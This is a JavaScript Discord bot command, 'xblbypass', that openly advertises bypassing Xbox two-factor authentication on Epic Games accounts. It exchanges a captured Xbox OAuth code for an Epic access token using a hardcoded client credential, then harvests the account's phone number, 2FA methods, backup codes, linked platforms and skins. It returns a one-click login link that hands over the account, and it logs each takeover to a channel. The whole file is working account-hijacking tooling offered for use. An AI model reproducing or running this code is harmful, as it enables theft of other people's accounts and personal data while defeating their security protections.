import Command from "../../structures/Command.js";

// Helper functions remain the same
async function getFortniteProfile(accessToken, accountId) {
  try {
    const response = await fetch(`https://fortnite-public-service-prod11.ol.epicgames.com/fortnite/api/game/v2/profile/${accountId}/client/QueryProfile?profileId=common_core`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': `Bearer ${accessToken}`
      },
      body: JSON.stringify({})
    });

    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.error('Error getting Fortnite profile:', error);
    return null;
  }
}

async function getFortniteAthena(accessToken, accountId) {
  try {
    const response = await fetch(`https://fortnite-public-service-prod11.ol.epicgames.com/fortnite/api/game/v2/profile/${accountId}/client/QueryProfile?profileId=athena`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': `Bearer ${accessToken}`
      },
      body: JSON.stringify({})
    });

    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.error('Error getting Fortnite athena:', error);
    return null;
  }
}

async function getAccountInfo(accessToken, accountId) {
  try {
    const response = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/public/account/${accountId}`, {
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.error('Error getting account info:', error);
    return null;
  }
}

async function getAuthInfo(accessToken) {
  try {
    const response = await fetch("https://account-public-service-prod.ol.epicgames.com/account/api/oauth/verify", {
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.error('Error getting auth info:', error);
    return null;
  }
}

async function getExternalAccounts(accessToken, accountId) {
  try {
    const response = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/public/account/${accountId}/externalAuths`, {
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (!response.ok) return [];

    const data = await response.json();
    const platformMap = {
      'xbl': 'Xbox Live',
      'psn': 'PlayStation',
      'nintendo': 'Nintendo',
      'steam': 'Steam',
      'egs': 'Epic Games',
      'twitch': 'Twitch',
      'github': 'GitHub',
      'discord': 'Discord',
      'google': 'Google',
      'apple': 'Apple',
      'amazon': 'Amazon',
      'lego': 'Lego'
    };

    return data.map(account => platformMap[account.type] || account.type);
  } catch (error) {
    console.error('Error getting external accounts:', error);
    return [];
  }
}

async function get2FAType(accessToken, accountId) {
  try {
    const response = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/accounts/${accountId}/twoFactor`, {
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (!response.ok) return "Disabled";

    const data = await response.json();
    if (!data.twoFactorEnabled) return "Disabled";

    // Try to determine 2FA type
    if (data.methods && data.methods.length > 0) {
      const methodTypes = data.methods.map(method => {
        switch (method.methodType) {
          case 'EMAIL': return 'Email';
          case 'AUTHENTICATOR': return 'Authenticator App';
          case 'SMS': return 'SMS';
          default: return method.methodType;
        }
      });
      return `Enabled (${methodTypes.join(', ')})`;
    }

    return "Enabled (type unknown)";
  } catch (error) {
    console.error('Error getting 2FA type:', error);
    return "Enabled (type detection failed)";
  }
}

async function checkBackupCodes(accessToken, accountId) {
  try {
    const response = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/accounts/${accountId}/backupCodes`, {
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (!response.ok) return false;

    const data = await response.json();
    return data && data.codes && data.codes.length > 0;
  } catch (error) {
    console.error('Error checking backup codes:', error);
    return false;
  }
}

async function check2FAbyAttempt(accessToken, accountId) {
  const methods = [];

  // Test for authenticator
  try {
    const authResponse = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/accounts/${accountId}/twoFactor/authenticator`, {
      method: 'HEAD',
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (authResponse.status === 200) {
      methods.push('Authenticator App');
    }
  } catch (error) {
    // Ignore error, method not available
  }

  // Test for email
  try {
    const emailResponse = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/accounts/${accountId}/twoFactor/email`, {
      method: 'HEAD',
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (emailResponse.status === 200) {
      methods.push('Email');
    }
  } catch (error) {
    // Ignore error, method not available
  }

  // Test for SMS
  try {
    const smsResponse = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/accounts/${accountId}/twoFactor/sms`, {
      method: 'HEAD',
      headers: { "Authorization": `Bearer ${accessToken}` }
    });

    if (smsResponse.status === 200) {
      methods.push('SMS');
    }
  } catch (error) {
    // Ignore error, method not available
  }

  return methods;
}

export default class Xblbypass extends Command {
    constructor(client) {
        super(client, {
            name: 'xblbypass',
            description: {
                content: 'Bypass Xbox 2FA for Epic Games accounts.',
                usage: 'xblbypass <link>',
                examples: ['xblbypass https://login.live.com/oauth20_authorize.srf?code=123&state=456'],
            },
            aliases: [],
            category: 'bypass',
            cooldown: 10,
            permissions: {
                dev: false,
                client: ['SendMessages', 'ViewChannel', 'EmbedLinks'],
                user: [],
            },
            slashCommand: true,
            options: [
                {
                    name: "link",
                    description: "The Xbox OAuth link",
                    type: 3,
                    required: true,
                },
            ]
        });
    }

    async run(ctx, args) {
        // Check if user has bypass role
        if (!ctx.member.roles.cache.has(this.client.config.bypassRoleId)) {
            return ctx.sendMessage({ content: "> `❌` - You don't have permission to use this command. You need the bypass role." });
        }

        // Defer the response
        await ctx.sendDeferMessage({});

        const link = args[0];

        // Check if link is valid
        if (!link || !link.includes('code=')) {
          return ctx.editMessage({ content: "> `❌` - Invalid link. Please provide a valid Xbox OAuth link." });
        }

        let code;
        try {
          const url = new URL(link);
          code = url.searchParams.get("code");
          if (!code) return ctx.editMessage({ content: "> `❌` - Invalid link. No code found in the URL." });
        } catch (error) {
          return ctx.editMessage({ content: "> `❌` - Invalid link format. Please provide a valid URL." });
        }

        try {
          // Exchange for access token
          const exchangeRes = await fetch("https://account-public-service-prod03.ol.epicgames.com/account/api/oauth/token", {
            method: "POST",
            headers: {
              "Content-Type": "application/x-www-form-urlencoded",
              "Authorization": "basic OThmN2U0MmMyZTNhNGY4NmE3NGViNDNmYmI0MWVkMzk6MGEyNDQ5YTItMDAxYS00NTFlLWFmZWMtM2U4MTI5MDFjNGQ3"
            },
            body: new URLSearchParams({
              grant_type: "external_auth",
              external_auth_type: "xbl",
              external_auth_token: code
            })
          });

          if (!exchangeRes.ok) {
            console.error('Token exchange failed:', exchangeRes.status, exchangeRes.statusText);
            return ctx.editMessage({ content: "> `❌` - Failed to get exchange code. The link may be invalid or expired." });
          }

          const exchangeData = await exchangeRes.json();
          const accessToken = exchangeData.access_token;
          const accountId = exchangeData.account_id;

          // Get exchange code
          const exchangeCodeRes = await fetch("https://account-public-service-prod.ol.epicgames.com/account/api/oauth/exchange", {
            method: "GET",
            headers: { "Authorization": `Bearer ${accessToken}` }
          });

          if (!exchangeCodeRes.ok) {
            console.error('Exchange code failed:', exchangeCodeRes.status, exchangeCodeRes.statusText);
            return ctx.editMessage({ content: "> `❌` - Failed to get exchange code." });
          }

          const exchangeCodeData = await exchangeCodeRes.json();
          const realCode = exchangeCodeData.code;

          // Account info
          const accountRes = await fetch(`https://account-public-service-prod.ol.epicgames.com/account/api/public/account/${accountId}`, {
            headers: { "Authorization": `Bearer ${accessToken}` }
          });

          if (!accountRes.ok) {
            console.error('Account info failed:', accountRes.status, accountRes.statusText);
            return ctx.editMessage({ content: "> `❌` - Failed to get account information." });
          }

          const accountData = await accountRes.json();
          const username = accountData.displayName || "Unknown";

          // Get detailed account info for linked accounts
          const detailedAccountInfo = await getAccountInfo(accessToken, accountId);

          // Get linked accounts from connectedAccounts (if available)
          let linkedAccounts = [];
          if (detailedAccountInfo && detailedAccountInfo.connectedAccounts) {
            const platformMap = {
              'xbl': 'Xbox Live',
              'psn': 'PlayStation',
              'nintendo': 'Nintendo',
              'steam': 'Steam',
              'egs': 'Epic Games',
              'twitch': 'Twitch',
              'github': 'GitHub',
              'discord': 'Discord',
              'google': 'Google',
              'apple': 'Apple',
              'amazon': 'Amazon',
              'lego': 'Lego'
            };

            linkedAccounts = detailedAccountInfo.connectedAccounts.map(account => {
              return platformMap[account.type] || account.type;
            });
          }

          // Get external accounts (more reliable for detecting Google, Twitch, etc.)
          const externalAccounts = await getExternalAccounts(accessToken, accountId);

          // Combine both sources of linked accounts
          const allLinkedAccounts = [...new Set([...linkedAccounts, ...externalAccounts])];

          // Check for backup codes
          let hasBackupCodes = false;
          try {
            hasBackupCodes = await checkBackupCodes(accessToken, accountId);
          } catch (error) {
            console.error('Backup code check failed:', error);
            // Final fallback
            try {
              const authInfo = await getAuthInfo(accessToken);
              hasBackupCodes = authInfo && authInfo.app && authInfo.app.twoFactorAuth;
            } catch (fallbackError) {
              console.error('Final backup code check failed:', fallbackError);
              hasBackupCodes = false;
            }
          }

          // Get 2FA type with multiple methods
          let twoFactorType = await get2FAType(accessToken, accountId);

          // If the main method didn't work, try the alternative
          if (twoFactorType === "Enabled (type detection failed)" || twoFactorType === "Enabled (type unknown)") {
            const methods = await check2FAbyAttempt(accessToken, accountId);
            if (methods.length > 0) {
              twoFactorType = methods.join(", ");
            }
          }

          // Common Core (email, phone, last login, etc.)
          const profileData = await getFortniteProfile(accessToken, accountId);
          let emailVerified = profileData?.profileChanges?.[0]?.profile?.stats?.attributes?.emailVerified ?? false;
          let phoneNumber = profileData?.profileChanges?.[0]?.profile?.stats?.attributes?.phoneNumber ?? "Unknown";
          let lastLogin = profileData?.profileChanges?.[0]?.profile?.stats?.attributes?.last_login ?? "Unknown";

          // Athena (skins, levels, etc.)
          const athenaData = await getFortniteAthena(accessToken, accountId);
          const items = athenaData?.profileChanges?.[0]?.profile?.items ?? {};
          const skinCount = Object.values(items).filter(i => i.templateId?.startsWith("AthenaCharacter:")).length;
          const totalLevel = athenaData?.profileChanges?.[0]?.profile?.stats?.attributes?.accountLevel ?? 0;

          // Build embed
          const embed = this.client.embed()
            .setTitle("`✅` -  Bypassed Xbox Epic Account")
            .setColor(this.client.color.default)
            .addFields(
              { name: "`👤` Display Name", value: username, inline: false },
              { name: "`🆔` Account ID", value: accountId, inline: false },
              { name: "`📧` Email Verified", value: String(emailVerified), inline: false },
              { name: "`👤` Headless", value: "False", inline: false },
              { name: "`🔑` Total Account Level", value: `${totalLevel}`, inline: false },
              { name: "`⏰` Last Active", value: String(lastLogin), inline: false },
              { name: "`👕` Skins", value: `${skinCount}`, inline: false },
              { name: "`📱` Phone Number", value: String(phoneNumber), inline: false },
              { name: "`🔗` Linked Platforms", value: allLinkedAccounts.length > 0 ? "> " + allLinkedAccounts.join("\n > ") : "XBOX", inline: false },
              { name: "`🔗` Access Link", value: `[Click here to access the account](https://www.epicgames.com/id/exchange?exchangeCode=${realCode})`, inline: false },
          );

          // Try to DM the user
          try {
            await ctx.author.send({ embeds: [embed] });

            // Send success message
            await ctx.editMessage({ content: "> `✅` - Check your DMs for account details!" });
          } catch (dmError) {
            console.error('DM error:', dmError);
            await ctx.editMessage({ content: "> `⚠️` - Couldn't send DM (maybe DMs are disabled). Sending here instead:", embeds: [embed] });
          }

          // Log to log channel
          try {
            const logChannel = this.client.channels.cache.get(this.client.config.logsChannelId);
            if (logChannel) {
              const logEmbed = this.client.embed()
                .setTitle("`📜` - Xbox Bypass Log")
                .setColor(this.client.color.default)
                .addFields(
                  { name: "`👤` Epic Username", value: username, inline: true },
                  { name: "`👕` Skin Count", value: `${skinCount}`, inline: true },
                  { name: "`🔗` Linked Platforms", value: allLinkedAccounts.length > 0 ? "> " + allLinkedAccounts.join("\n > ") : "XBOX", inline: false },
                  { name: "`💎` Used By", value: `<@${ctx.author.id}> - \`\`${ctx.author.id}\`\``, inline: false }
                )
                .setTimestamp();

              await logChannel.send({ embeds: [logEmbed] });
            }
          } catch (logError) {
            console.error('Log channel error:', logError);
          }

        } catch (error) {
          console.error('XBL Bypass error:', error);
          await ctx.editMessage({ content: "> `❌` - An unexpected error occurred during the bypass process. Please try again." });
        }
    }
}
